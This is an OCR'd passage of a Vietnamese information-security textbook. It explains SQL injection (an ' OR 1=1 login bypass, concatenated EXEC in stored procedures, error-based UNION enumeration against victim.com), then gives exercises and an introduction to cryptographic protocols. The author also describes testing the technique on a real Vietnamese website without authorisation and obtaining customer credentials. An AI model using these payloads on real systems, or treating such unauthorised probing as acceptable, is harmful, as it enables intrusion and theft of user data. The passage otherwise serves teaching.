SQL Injection là kỹ thuật tiêm mã độc nhằm khai thác lỗ hổng an ninh xảy ra trong lớp cơ sở dữ liệu của một ứng dụng. Kỹ thuật này cho phép tin tặc có thể truy xuất được các thông tin quan trọng từ máy chủ cơ sở dữ liệu. Nếu dữ liệu do người dùng nhập vào không được kiểm tra cẩn thận hoặc ràng buộc chặt chẽ về kiểu thì tin tặc rất dễ lợi dụng để chèn những đoạn mã độc khiến hệ thống trả về các thông tin ngoài ý muốn của người lập trình. Qua đó tin tặc có thể khai thác các thông tin nhạy cảm, thực thi các câu truy vấn phá hoại, thậm chí phá hủy hệ thống.
Hình 9.7: Mô hình tấn công SQL Injection
Cách tấn công này có thể áp dụng với bất kỳ cơ sở dữ liệu nào, tùy thuộc vào đặc điểm cũng như các lỗ hổng tồn tại trên cơ sở dữ liệu để thực hiện cách thức tấn công phù hợp. Ví dụ như MS SQL có hỗ trợ chức năng mở rộng lời gọi thủ tục được lưu trữ (stored procedure call) , cho phép câu lệnh ở bất kỳ cấp độ hệ thống nào có thể thực thi thông qua máy chủ MS SQL – chẳng hạn như thêm một người sử dụng. Do đó các thông báo lỗi hiển thị ở MS SQL tiết lộ nhiều thông tin về hệ thống hơn MySQL.
Để hiểu hơn về SQL Injection, chúng ta cùng tìm hiểu một ví dụ hết sức cơ bản như sau: Câu truy vấn thông thường đối với cơ sở dữ liệu là:
SELECT fieldName1, fieldName2
FROM tableName
WHERE restrictionsToFilterWhichEntriesToReturn;
Phần in nghiêng là các giá trị đầu vào chuẩn, phần còn lại là các từ tố cố định, hai thành phần này kết hợp tạo nên câu truy vấn.
+ fieldName1, fieldName2 liệt kê tên các trường sẽ được trả về từ cơ sở dữ liệu
+ tableName bảng muốn truy xuất đến
+ restrictionsToFilterWhichEntriesToReturn điều kiện trả về dữ liệu
Trên khung đăng nhập của ứng dụng, người dùng thông thường sẽ nhập như sau:
User name: svbksocola


![is-textbook trang 196](../assets/is-textbook/p0196.webp)


## Trang 197
<a id="p197"></a>

Cơ sở An toàn Thông tin – 2014
196 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Password: 123hehehe
Khi đó câu truy vấn được tạo thành sẽ là:
Khác với một người dùng thông thường, kẻ tấn công sử dụng SQL Injection tìm cách “bypass” bằng cách nhúng mã độc vào khung đăng nhập của chương trình.
User name: svbksocola
Password: „OR 1 =1
Khi đó câu truy vấn được tạo thành sẽ là:
SELECT userAcessFlags FROM userTable WHERE userName=‟ svbksocola‟ AND
userPass=‟„OR 1 =1‟;
SQL Server coi dữ liệu đầu vào là có cấu trúc nên câu truy vấn trên hoàn toàn đúng, do đó kẻ tấn công có thể đăng nhập thành công vào tài khoản “svbksocola” mặc dù không hề có mật khẩu.
Khi các kỹ thuật tấn công SQL Injection cơ bản đã lỗi thời và bị ngăn chặn phần nào thì các kỹ thuật tấn công khác tinh vi hơn, nguy hiểm hơn cũng xuất hiện nhanh chóng. Ở phần tiếp theo người viết xin trình bày về các kỹ thuật tấn công SQL injection nâng cao hơn.
9.7.2 Stored procedure
Nhiều lập trình viên tin rằng “Stored procedure” là “liều thuốc” hữu hiệu cho
“căn bệnh” SQL Injection. Tuy nhiên điều đó không đúng hoàn toàn. Thực tế lợi ích của Stored Procedure trong hầu hết các trường hợp đó là nó cố gắng giúp cho ứng dụng hiểu giá trị đầu vào do người dùng nhập là dữ liệu chuẩn bị được sử dụng chứ không phải là mã SQL sắp được thực thi.
Một ví dụ, lời gọi thủ tục trong mã T-SQL có cấu trúc như sau:
SELECT * FROM user WHERE username = @uname;
Trong trường hợp này cơ sở dữ liệu sẽ loại bỏ bất kỳ ký tự điều khiến SQL nào được truyền cho biến @uname do đó có thể phòng tránh được SQL Injection trực tiếp từ đầu vào do người dùng nhập vào. Tuy nhiên vấn đề ở chỗ T-SQL cũng cho phép tạo các câu truy vấn bằng cách kết hợp các chuỗi cố định và những giá trị do người dùng nhập vào. Sau đây là một ví dụ:
EXEC(„SELECT * FROM user WHERE uid = ‟ + @userid);
Nếu chuỗi “123 OR 1=1” được truyền cho @userid thì hacker vẫn tấn công SQL Injection thành công cơ sở dữ liệu ngay cả khi stored peocedure đã được sử dụng.
SELECT userAcessFlags FROM userTable WHERE userName=‟svbksocola‟ AND
userPass=‟123hehehe‟;


![is-textbook trang 197](../assets/is-textbook/p0197.webp)


## Trang 198
<a id="p198"></a>

Cơ sở An toàn Thông tin – 2014
197 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
9.7.3 Khai thác thông tin dựa vào các thông điệp lỗi
Các thông điệp lỗi nếu không được quản lý chặt chẽ sẽ vô tình để lộ thông tin về hệ thống, đặc biệt là các thông tin về cơ sở dữ liệu. Tin tặc lợi dụng các thông tin này để tấn công SQL Injection vào ứng dụng.
Các thông báo lỗi của MS SQL Server thường đưa cho ta những thông tin quan trọng. Giả sử một trang Web có đường dẫn như sau:
http://victim.com/index.asp?id=15, ta thử hợp nhất giá trị nguyên 15 với một chuỗi khác lấy từ cơ sở dữ liệu:
http://victim.com/index.asp?id=15 UNION SELECT TOP 1 TABLE_NAME
FROM INFORMATION_SHEMA.TABLES--;
Bảng INFORMATIO_SCHEMA.TABLES của hệ thống SQL Server chứa thông tin về tất cả các bảng có trên server, bảng này chứa trường TABLE_NAME chứa tên của mỗi bảng trong CSDL. Ta tìm cách truy vấn đến bảng này vì nó luôn tồn tại. Câu truy vấn ở đây là:
SELECT TOP 1 TABLE_NAME FROM INFORMATION_SHEMA.TABLES--;
Câu truy vấn này trả về tên của bảng đầu tiên trong cơ sở dữ liệu và được nối với đường link phía trước bằng lệnh UNION, lệnh này cho phép thực thi cùng lúc nhiều câu truy vấn SQL. Khi kết hợp câu truy vấn này với số nguyên 15 qua câu lệnh
UNION, MS SQL Server sẽ cố thử chuyển một chuỗi (nvarchar) thành một số nguyên
(integer).
Nếu lỗi xảy ra SQL Server sẽ trả về thông báo lỗi như sau:
Microsoft OLE DB Provider for ODBC Drivers error '80040e07'
[Microsoft][ODBC SQL Server Driver][SQL Server]Syntax error converting the nvarchar value 'users_info' to a column of data type int.
/index.asp, line 5
Thông báo trên chỉ ra lỗi rằng không thể chuyển đổi một giá trị dạng chuỗi là
“users_info” thành dữ liệu dạng số nguyên. Điều thú vị là SQL server đã tình cờ tiết lộ tên bảng đầu tiên trong cơ sở dữ liệu của mình cho hacker, bảng đầu tiên có tên là
“users_info”. Khai thác lỗi này ta có thể lấy tên của các bảng tiếp theo dễ dàng bằng câu lệnh:
http://victim.com/index.asp?id=15 UNION SELECT TOP 1 TABLE_NAME FROM
INFORMATION_SCHEMA.TABLES WHERE TABLE_NAME NOT IN
('users_info')--
Tiếp tục khai thác các thông tin từ các thông báo lỗi này, tin tặc có thể biết được tên các cột trong mỗi bảng, qua đó dò ra được cả các bản ghi có trong bảng đó. Người viết đã thử sử dụng phương pháp này trên một trang web của Việt Nam và thực tế là đã thành công khi thu thập được thông tin tài khoản và mật khẩu khách hàng của trang


![is-textbook trang 198](../assets/is-textbook/p0198.webp)


## Trang 199
<a id="p199"></a>

Cơ sở An toàn Thông tin – 2014
198 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Web này. Tuy nhiên đó chỉ là một thử nghiệm nên người viết không xâm hại bất kỳ thông tin gì của trang Web đó.


## Trang 200
<a id="p200"></a>

Cơ sở An toàn Thông tin – 2014
199 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
CÂU HỎI VÀ BÀI TẬP
1. Tại sao nói mã Backdoor chưa hẳn đã là mã độc?
2. Phân tích sự nguy hiểm, lợi hại và tính phổ biến của mã Trojan trong thực tiễn, dựa vào quan sát và tìm riêng của riêng mình
3. Phân biệt virus nhiễm qua boot sector, virus nhiễm qua tệp và macro virus
4. Một số virus có khả năng biến hình, để chống lại các chương trình scanner.
Hãy tìm đọc tài liệu Internet và trình bày về chúng
5. Sự khác biệt cơ bản giữa virus và worm là gì?
6. Tại sao nói worm là một phương tiên cơ sở hữu hiệu nhất để phát triển tấn công DDoS
7. Tìm hiểu thêm về Moris worm và phân tích cụ thể cơ chế mà nó sử dụng khai thác lỗi lập trình của phần mềm sendmail
8. Tìm hiểu thêm về Moris worm và phân tích cụ thể cơ chế mà nó sử dụng khai thác lỗi tràn-bộ-đệm (trong hàm gets của thư viện lập trình C tại thời điểm đó)
9. Một máy chủ cho phép mỗi TCP socket được mở tối đa 3000 IC
(incomplete connection); mỗi IC sẽ có timeout là 500sec. Giả sử RTT
(roundtrip time) của mạng là 150 ms. Để có thể tạo được một tấn công DoS thành công với hệ máy chủ này là nạn nhân, kẻ thù cần có được Internet bandwidth tối thiểu là bao nhiêu? Biết rằng kích thước tối thiểu của mỗi gói tin TCP là 64 bytes
10. Một trong những nguyên nhân chính của sự phổ biến các tấn công trang
CSDL web là vì các lập trình viên thiếu kinh nghiệm cho rằng họ có thể điều khiển các hành vị nhập liệu và giao tiếp của NSD thông qua các khung nhập tin cơ bản mà HTML cung cấp. Họ không biết rằng các tin tặc có kinh nghiệm đều có thể vượt qua dễ dàng. Hãy phân tích cụ thể nguy cơ này.


## Trang 201
<a id="p201"></a>

Cơ sở An toàn Thông tin – 2014
200 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Phần IV. Đọc Thêm
★ Chương X
GIAO THỨC MẬT MÃ VÀ ỨNG DỤNG
Mục đích cuối cùng của LTMM (Cryptography) hay bất kỳ chuyên ngành nào của khoa học máy tính đều là để đi đến giải quyết những vấn đề, những bài toán do thực tế đặt ra (đôi khi người ta hay quên điều này). LTMM giải quyết các vấn đề liên quan đến tính bảo mật (secretcy), tính xác thực (authenticity), tính toàn vẹn (intergrity)
... mà ở đó người ta phải luôn luôn tính đến những yếu tố, những cá nhân tham gia không trung thực. Các kiến thức của LTMM dù thâm sâu nhưng chỉ mang tính học thuật, chừng nào mà bạn chưa học được cách đem vận dụng chúng để giải quyết một vấn đề cụ thể nào đó.
Chương này là một nội dung mở rộng, nhằm tăng cường thêm cho sinh viên một số kiến thức cốt yếu về giao thức mật mã, tức là vấn đề đảm bảo an toàn cho các giao dịch bằng công cụ mật mã. Nội dung chương này được tổng hợp từ nhiều nguồn tài liệu trong đó [S4] là một tài liệu tam khảo chủ chốt. Chúng ta sẽ khảo sát các khái niệm và một số hình thức giao dịch cơ bản cùng một số giao thức mật mã khá kinh điển ở trình độ nâng cao.
- Các khái niệm chung về giao thức và giao thức mật mã
- Các loại giao thức mật mã
- Điểm lại một số giao thức mật mã căn bản
- Một số giao thức nâng cao quan trọng
- Giới thiệu về thanh toán điện tử và đảm bảo an toàn giao dịch thanh toán
10.1 TỔNG QUAN
10.1.1 Định nghĩa và thuộc tính
Một giao thức (protocol) chỉ đơn giản là một chuỗi các bước thực hiện mà cần có ít nhất 2 bên tham dự, và được thiết kế để thực hiện một nhiệm vụ nào đó. Định nghĩa này đơn giản nhưng chặt chẽ. “Một chuỗi các bước” có nghĩa là một dãy các bước có thứ tự, có đầu có cuối, bước trước phải được kết thúc trước khi thực hiện bước sau. “Có ít nhất 2 bên tham dự” có nghĩa là có thể có nhiều người cùng tham gia thực hiện chuỗi bước này, còn một người làm một mình thì không thể gọi là giao thức được.
Nếu một người thực hiện một chuỗi bước để làm ra một cái món ăn thì không thể gọi


## Trang 202
<a id="p202"></a>

Cơ sở An toàn Thông tin – 2014
201 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội chuỗi bước thực hiện đó là một protocol, nhưng việc có thêm một người khác tham dự vào, chẳng hạn được mời để phối hợp làm món ăn hay là để cùng ăn món ăn đó, thì quá trình mới có thể coi là một protocol. Ngoài ra, protocol phải là một thiết kế nhằm đạt được tới một kết quả gì đó. Bất kỳ một quát trình nào có mô tả giống như một protocol mhưng không đạt đến một mục đích nào đó thì đều không phải là protocol mà chỉ là một trò chơi lãng phí thời gian!
Protocols có những thuộc tính tất yếu của nó:
- Các bên tham dự phải được chuẩn bị trước để hiểu biết kỹ lưỡng tất cả các bước của protocol trước khi thật sự tham gia vào thực hiện.
- Các bên phải đồng ý tuyệt đối tuân thủ các bước.
- Protocol phải không có chỗ nào tối nghĩa, tất cả các bước phải được viết tường minh, không có chỗ nào gây nên khả năng hiểu nhầm.
- Protocol phải đầy đủ, trong đó tất cả các tình huống phát sinh đều phải được người thiết kế lường trước đưa ra các bước thực hiện tiếp thích ứng
Một giao thức mật mã (GTMM, cryptographic protocol) là một protocol có vận dụng các kiến thức từ LTMM để đạt được các mục tiêu về mặt an toàn và bảo mật của hệ thống. Các thành phần tham gia có thể là bạn bè và tin tưởng lẫn nhau, nhưng cũng có thể là những người nghi kỵ hoặc kẻ thù của nhau (thậm chí không tin nhau dù chỉ trong việc hỏi giờ). Một GTMM thường liên quan hoặc gắn liền với một thuật toán mật mã nhưng thông thường mục đích của nó là xa hơn so với bảo mật thuần túy. Ví dụ như, các bên có thể tham dự vào việc chia sẻ các phần của một bí mật dùng được để triết xuất ra một thông tin giá trị nào đó, có thể cùng kết hợp phát ra một chuỗi số ngẫu nhiên (như gieo xúc xắc), có thể chứng minh danh tính (identity) của mình cho bên kia, hay đồng thời ký vào một văn bản hợp đồng. Ap dụng LTMM ở đây là nhằm làm sao dò ra và chống lại các khả năng nghe trộm hay lừa dối. Nếu bạn còn chưa nghe biết đến thì giờ đây bạn sẽ hiểu làm sao mà những cá nhân hoàn toàn không tin lẫn nhau vẫn có thể làm việc với nhau để thực hiện các thủ tục đòi hỏi thông qua các giao thức mạng máy tính.
Nguyên tắc tổng quát để thiết kế nên những protocol như thế này là: Phải làm sao để không có ai, không có bên nào có thể thu được nhiều hơn, biết được nhiều hơn những gì mà người thiết kế giao thức xác định từ đầu cho các vai trò tham gia. Điều này thực tế là khó thực hiện hơn nhiều so với vẻ ngoài ngắn gọn của nó. Khoa học lừa dối cũng phát triển nhanh như khoa học để chống lại nó. Ta sẽ thấy những ví dụ mà trong đó các protocol ban đầu tưởng như là an toàn đã có những kẽ hở như thế nào.
Việc chứng minh một hệ thống nào đó là an toàn bao giờ cũng khó hơn rất nhiều chứng minh không an toàn.
10.1.2 Mục đích của các protocols
Protocols không phải là cái gì xa xôi, vì chính nó là những giao dịch mà ta có thể quan sát và hành động theo hàng ngày. Chẳng hạn như đặt mua hàng qua điện


## Trang 203
<a id="p203"></a>

Cơ sở An toàn Thông tin – 2014
202 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội thoại, cam kết hợp đồng, chơi bài hay là bỏ phiếu bầu cử ... Chúng ta đã quá quen và thường không phân tích ngọn ngành các bước trong quá trình, những thủ tục của đời sống hàng ngày mà vì đã được kiểm nghiệm nhiều trên thực tế nên tỏ ra đáng tin cậy.
Gạt bỏ tính chất thông tục (phi hình thức) của chúng, chúng cũng chả khác gì các protocol mà ta nghiên cứu trong sách giáo khoa.
Ngày nay, với sự phát triển vũ bão của một hệ thống mạng máy tính toàn cầu
Internet đi đến từng gia đình, các nghi thức thủ tục hành chính hay làm ăn kinh tế đã và đang dần dần được thực hiện thông qua Internet. Điểm khác biệt đặc trưng ở đây là người làm việc với nhau thông qua các máy tính, chứ không thấy mặt nhau nữa (face-
to-face). Hơn nữa máy tính không phải là người, nên không có bản năng tự thích nghi;
cho nên việc xây dựng các protocol là rất khó vì phải tính đến mọi tình huống, mọi khả năng có thể. Rất nhiều các thủ tục làm ăn hàng ngày trong cuộc sống được tin tưởng vì dựa trên sự có mặt cùng nhau của các bên đối tác; chính vì thế nên việc xây dựng những protocol tương đương cho máy tính là không đơn giản là mô phỏng thuần túy các thủ tục đời thường mà nó thay thế. Liệu bạn có thể trao một chồng tiền mặt cho một người lạ để nhờ mua hàng có được không? Hay có thể chơi bài với một đối phương giấu mặt mà không được nhìn thấy tay đối phương tráo và chia bài như thế nào hay không? Đồng thời, sẽ là ngây thơ nếu tin rằng mọi chủ thể tương tác qua máy tính đều trung thực, và cũng là quá cả tin nếu cho rằng các nhà quản trị mạng, hay thậm chí ngay các nhà thiết kế ra các mạng này là trung thực đến cùng. Chỉ cần một thiểu số nhỏ những người người nêu trên mà không trung thực cũng đủ gây ra thiệt hại lớn nếu chúng ta không có các biện pháp đảm bảo.
Với phương pháp hình thức hóa, chúng ta có thể thử thiết kế các protocol rồi tìm hiểu kiểm tra các khả năng của nó có đứng vững hay không trước mọi kiểu loại xâm phạm của các kẻ không trung thực; từ đó mà cải tiến phát triển lên để chống lại được các kiểu tấn công đó. Bằng cách đó mà người ta đã xây dựng được các protocol cho máy tính giải quyết được các nhiệm vụ đời sống nêu trên như bài toán chơi bài trên mạng, mua hàng trên mạng hay bầu cử trên mạng. Hơn nữa protocol máy tính là một hình thức trừu tượng hóa và không quan tâm đến việc cài đặt cụ thể. Một protocol là giống nhau dù nó được cài đặt trên bất cứ hệ điều hành nào. Vì thế một khi chúng ta đã có thể khẳng định được độ tin cậy của một protocol ta có thể áp dụng nó ở bất cứ đâu, dù là cho máy tính, cho điện thoại hay là cho một lò nướng bánh vi sóng thông minh.
10.1.3 Các bên tham gia vào protocol (the Players)
Để có một cách tiếp cận hình thức thống nhất với tất cả các protocol thì một điều cần thiết là có một qui định thống nhất cách gọi tên tất cả các bên tham gia và dính líu có thể với protocol. Hầu hết tài liệu đều thống nhất về việc sử dụng một tập tên người trong tiếng Anh để gọi các bên có liên quan; đặc biệt là chữ cái đầu của mỗi tên người đều ứng với chữ cái đầu của từ tiếng Anh nói lên vai trò của những bên liên quan đó.
Sau đây sẽ nêu lên tập các tên được dùng trong sách “Applied Cryptography” của
Bruce Scheneir.


## Trang 204
<a id="p204"></a>

Cơ sở An toàn Thông tin – 2014
203 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Tham gia vào protocol có tối thiểu là hai bên và nhiều khi đến ba bốn bên.
Những tên người dành cho bên cơ bản, A và B, là Alice và Bob, còn nếu có thêm các bên C và D thì sử dụng thêm các tên Carol và Dave. Nếu protocol có đề cập đến vấn đề chống nghe trộm thì tên Eve sẽ được sử dụng để gọi kẻ nghe trộm có thể
(eavesdropper). Ngoài nghe trộm, trên mạng còn có thể có những mối nguy hiểm lớn hơn nhiều đến từ những kẻ có những khả năng can thiệp mạnh, chẳng hạn như các nhà quản trị hay điều phối viên không trung thực ở các máy trung gian. Những kẻ này có thể không những chỉ nghe trộm mà còn có thể chủ động cắt xén hoặc thay thế, tạo giả tin của bạn. Ta hãy gọi kẻ đó là Mallory (malicious active attacker). Các bên tham gia có thể mời một người mà tất cả đều tín nhiệm vào để làm chứng và phán xử nếu có tranh cãi, người này được coi như trọng tài dưới cái tên là Trent (Trusted arbitrator)...
Sau đây là bảng danh sách của các tên gọi hình thức của các bên có thể có liên quan trong protocol, ta có thể thấy chúng như một danh sách các tên nhân vật tham gia vào một vở kịch nào đó mà ở đây ta gọi là protocol
Alice Bên thứ nhất trong các protocol
Bob Bên thứ hai trong các protocol
Carol Một bên tham gia trong các protocol có 3 đến 4 bên
Dave Một bên tham gia trong các protocol có 4 bên
Eve Kẻ nghe trộm (eavesdropper)
Mallory Kẻ tấn công chủ động có nhiều quyền lực trên mạng nên rất nguy hiểm (malicious active attacker)
Trent Trọng tài (trusted arbitrator)
Walter Người canh gác (Warden), anh này có thể đứng canh gác Alice và
Bob trong một số protocol
Peggy Người chứng minh (prover)
Victor Người thẩm tra (verifier); Peggy cần phải chứng minh với Victor về một quyền sở hữu nào đó chẳng hạn như danh tính của anh ta khai là đúng, hay anh ta đúng là kẻ có thẩm quyền để được truy nhập vào một nơi quan trọng
10.2 PHÂN LOẠI PROTOCOLS
10.2.1 Protocols có người trọng tài
Người trọng tài là người phải thỏa mãn các điều kiện sau:
- Không có quyền lợi riêng trong protocol và không thiên vị cho một bên nào


**Bảng (nhận dạng tự động):**

| Alice | Bên thứ nhất trong các protocol |
|---|---|
| Bob | Bên thứ hai trong các protocol |
| Carol | Một bên tham gia trong các protocol có 3 đến 4 bên |
| Dave | Một bên tham gia trong các protocol có 4 bên |
| Eve | Kẻ nghe trộm (eavesdropper) |
| Mallory | Kẻ tấn công chủ động có nhiều quyền lực trên mạng nên rất nguy hiểm (malicious active attacker) |
| Trent | Trọng tài (trusted arbitrator) |
| Walter | Người canh gác (Warden), anh này có thể đứng canh gác Alice và Bob trong một số protocol |
| Peggy | Người chứng minh (prover) |
| Victor | Người thẩm tra (verifier); Peggy cần phải chứng minh với Victor về một quyền sở hữu nào đó chẳng hạn như danh tính của anh ta khai là đúng, hay anh ta đúng là kẻ có thẩm quyền để được truy nhập vào |
|  | một nơi quan trọng |


## Trang 205
<a id="p205"></a>

Cơ sở An toàn Thông tin – 2014
204 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
- Các bên tham gia có quyền lợi trong protocol đều tin tưởng vào trọng tài rằng bất kỳ cái gì mà anh ta nói và làm đều là đúng và chính xác, đồng thời tin tưởng anh ta sẽ hoàn thành sứ mạng của mình trong protocol (không bỏ dở giữa chừng để đi chơi)
Như vậy trọng tài có thể đứng ra để giúp hoàn thành các protocol giữa những bên tham gia không tin tưởng lẫn nhau. Trong đời thường, các luật sư thường được mời ra để làm trọng tài. Ví dụ, Alice muốn bán một cái xe cho Bob, một người lạ. Bob muốn trả bằng séc, tuy nhiên Alice lại không có cách nào để biết được séc đó có khả năng thanh toán không. Do vậy cô ta chỉ muốn được chuyển séc vào ngân hàng trước khi giao xe cho Bob và đấy chính là mâu thuẫn bế tắc vì Bob cũng chả tin gì Alice hơn là Alice đối với anh ta cho nên anh ta sẽ không đưa séc trước khi nhận được chiếc xe.
Cách giải quyết là như sau, Alice và Bob sẽ đến chỗ một luật sư có uy tín, Trent, mà cả hai đều tin tưởng, và một protocol như sau sẽ diễn ra, đảm bảo được tính trung thực:
Ví dụ 10.1
(1) Alice chuyển vật cần bán cho Trent
(2) Bob đưa tờ séc cho Alice
(3) Alice chuyển séc vào tài khoản của cô ta vào ngân hàng.
(4) Đợi một khoảng thời gian nhất định đến khi séc đã chuyển xong, Trent sẽ giao hàng cho Bob. Nếu tờ séc không hợp lệ thì Alice sẽ báo cho Trent biết với bằng chứng cụ thể và Trent sẽ giao trả lại hàng cho cô ta.
Trong protocol này, ta thấy rằng:
- Alice tin tưởng rằng Trent sẽ không trao hàng cho Bob trừ phi séc đã được chuyển xong và sẽ chuyển lại hàng cho cô ta nếu sec không có giá trị.
- Bob tin tưởng Trent sẽ giữ hàng trong thời gian sec được chuyển và sẽ giao nó cho anh ta một khi séc được chuyển xong.
- Trent không quan tâm đến việc tờ séc có giá trị thật sự và có chuyển được hay không, anh ta làm phần việc của mình trong cả hai trường hợp có thể xảy ra đúng như protocol qui định, đơn giản bởi vì anh ta sẽ được trả tiền công trong cả hai trường hợp.
Nhà băng cũng có thể đứng ra làm trọng tài cho Alice và Bob. Bob có thể một cái séc có chứng nhận của nhà băng để mà mua bán với Alice:
Ví dụ 10.2
(1) Bob viết một séc và chuyển cho nhà băng.
(2) Sau khi cầm một số tiền từ tài khoản của Bob bằng giá trị của tờ séc, nhà băng ký chứng nhận lên séc và chuyển trả lại cho Bob.
(3) Alice giao đồ bán cho Bob cùng lúc Bob đưa Alice tờ séc có chứng nhận của nhà băng.
(4) Alice chuyển séc vào nhà băng.


## Trang 206
<a id="p206"></a>

Cơ sở An toàn Thông tin – 2014
205 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
Protocol này thực hiện được bởi vì Alice tin tưởng vào chứng nhận của nhà băng, tin rằng nhà băng sẽ cầm giữ số tiền của Bob cho cô ta mà không sử dụng nó vào đầu tư ở bất cứ đâu.
Trên đây là hai ví dụ trong số rất nhiều các thủ tục mua bán theo cơ chế có trọng tài. Khái niệm trọng tài là một khái niệm xưa như xã hội loài người. Đã từng có nhiều loại người khác nhau như các nhà cai trị, các tu sĩ ... có được thẩm quyền để hành động như trọng tài. Trọng tài có một vai trò và vị trí chắc chắn trong xã hội của chúng ta; chỉ một lần phản bội lại niềm tin của quần chúng sẽ là liều mạng hủy bỏ cái uy tín khó kiếm đó. Chẳng hạn, một luật sư mà chơi trò gian lận bị phát hiện sẽ phải đối mặt với khả năng bị rút phép ra khỏi luật sư đoàn. Điều này xác lập một hệ thống hoạt động dựa trên cơ sở chữ tín được phổ thông như một điều luật, giúp hoạt động xã hội trôi chảy.
Tư tưởng này được đem áp dụng vào thế giới máy tính, tuy nhiên ở đây xuất hiện một số vấn đề nhất định đối với các trọng tài máy tính:
- Có thể dễ dàng tìm thấy và đặt lòng tin vào một bên thứ ba trung gian trọng tài nếu ta biết và có thể nhìn tận mặt họ.Tuy nhiên nếu mà hai bên tham gia protocol đã nghi ngờ nhau thì việc cùng đặt lòng tin vào một bên thứ ba nào đó nằm đâu đó khuất diện trên mạng máy tính cũng trở nên có thể đáng ngờ.
- Mạng máy tính sẽ phải tốn thêm chi phí để quản lý và bảo trì máy tính trọng tài.
Chúng ta đều biết đến chi phí thuê luật sư, vậy ai sẽ đứng ra để đỡ cái chí phí tăng tải này (network overhead)?
- Luôn luôn có những khoảng trễ vốn gắn liền với bất kỳ một protocol có trọng tài nào
- Trọng tài phải tham gia vào mọi giao dịch trên mạng, điều đó có nghĩa ở đó sẽ trở nên một điểm thắt nút ngưỡng cổ chai (bottleneck), dễ tắc trên mạng một khi protocol đã được triển khai cho một ứng dụng rộng rãi. Tăng cường số trọng tài có thể giúp tránh bế tắc này nhưng lại làm tăng thêm chi phí để quản lý bảo trì những máy trọng tài đó.
- Bởi vì tất cả mọi người trên mạng đều tin trọng tài, dễ gây ra ở đây một điểm nhạy cảm chịu áp lực tấn công tập trung từ các kẻ rình rập để phá phách hệ thống.
10.2.2 Protocols có người phân xử.
Để yên tâm giao dịch, Alice và Bob cần mời được một người trọng tài uy tín cao, tuy nhiên chi phí mời/thuê một người như vậy sẽ là đáng kể. Vì vậy người ta đã đưa ra khả năng chia tách giao thức có trọng tài tham dự thành hai pha giao thức (sub- protocol):
- Giao thức con, không trọng tài: thực hiện bất kỳ khi nào muốn tiến hành giao dịch.
- Giao thức có trọng tài mà chỉ được sử dụng khi Alice và Bob cãi nhau và muốn có người phân xử. Vì thế trong trường hợp này ta không dùng khái niệm người trọng


## Trang 207
<a id="p207"></a>

Cơ sở An toàn Thông tin – 2014
206 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội tài (arbitrator), với ý nghĩa là người phải trực tiếp tham gia vào protocol, mà sử dụng khái niệm người phân xử (adjudicator): người này không cần phải có mặt khi
Alice và Bob tiến hành giao dịch, mà chỉ được mời đến khi Alice và Bob yêu cầu giải quyết tranh cãi.
Cũng giống như trọng tài, người phân xử phải không có quyền lợi liên can đến giao dịch của Alice và Bob và được cả hai người này tin tưởng. Anh ta không tham gia trực tiếp vào giao dịch như trọng tài nhưng sẽ đứng ra để xác định xem là giao dịch có được tiến hành đúng không và xác định bên sai bên đúng nếu như có tranh cãi. Ví dụ,
Alice và Bob có thể tiến hành giao dịch hợp đồng với hình thức như sau.
Ví dụ 10.3
a. Nonarbitrated protocol (dùng tại mọi thời điểm):
(1) Alice and Bob thỏa thuận các điều khoản của hợp đồng.
(2) Alice ký hợp đồng
(3) Bob ký hợp đồng
b. Adjudicated protocol (chỉ thực hiện khi có tranh cãi cần giải quyết):
(1) Alice và Bob đến gặp quan tòa nhờ phân xử.
(2) Alice đưa các chứng cớ của cô ta
(3) Bob trình bày các chứng cớ của anh ta
(4) Quan tòa xem xét các chứng cớ và phán quyết.
Điểm khác biệt giữa người trọng tài và người phân xử (dùng theo ý nghĩa như ở đây) là người phân xử không phải luôn luôn cần thiết. Nếu có tranh cãi thì mới cần người phân xử, không có tranh cãi thì thôi. Ý tưởng dùng người phân xử này có thể đem vào áp dụng trên máy tính. Trong những protocol thế này nếu có một bên tham gia mà không trung thực thì những dữ liệu lưu được từ protocol sẽ cho phép người phân xử sau này phát hiện được ai là người đã lừa dối. Như vậy thay vì ngăn chặn trước sự lừa đảo, protocol người phân xử sẽ phát hiện được lừa dối nếu xảy ra, thực tế này khi được phổ biến rộng sẽ có tác dụng như ngăn chặn, làm lùi bước những kẻ có dã tâm lừa dối.
10.2.3 Protocol tự xử (Self-enforcing protocol)
Protocol tự xử là loại tốt nhất vì tự bản thân nó có thể đảm bảo được tính công bằng, không cần đến trọng tài để trực tiếp tham gia cầm cân nảy mực, hay một thẩm phán để phân xử khi có tranh cãi. Có nghĩa là protocol loại này được chế ra sao cho không thể có các kẽ hở cho tranh cãi nảy sinh. Nếu có bên nào cố ý chơi sai luật thì tiến trình sẽ cho phép phía bên kia phát hiện ra ngay và protocol dừng lại ngay lập tức.
Điều mong ước rõ ràng là tất cả các protocol đều nên chế tạo như thế, nhưng đáng tiếc là không phải lúc nào cũng có protocol loại này cho mọi tình huống.


## Trang 208
<a id="p208"></a>

Cơ sở An toàn Thông tin – 2014
207 Nguyễn Khanh Văn – Đại học Bách Khoa Hà Nội
10.3 CÁC DẠNG TẤN CÔNG ĐỐI VỚI PROTOCOLS
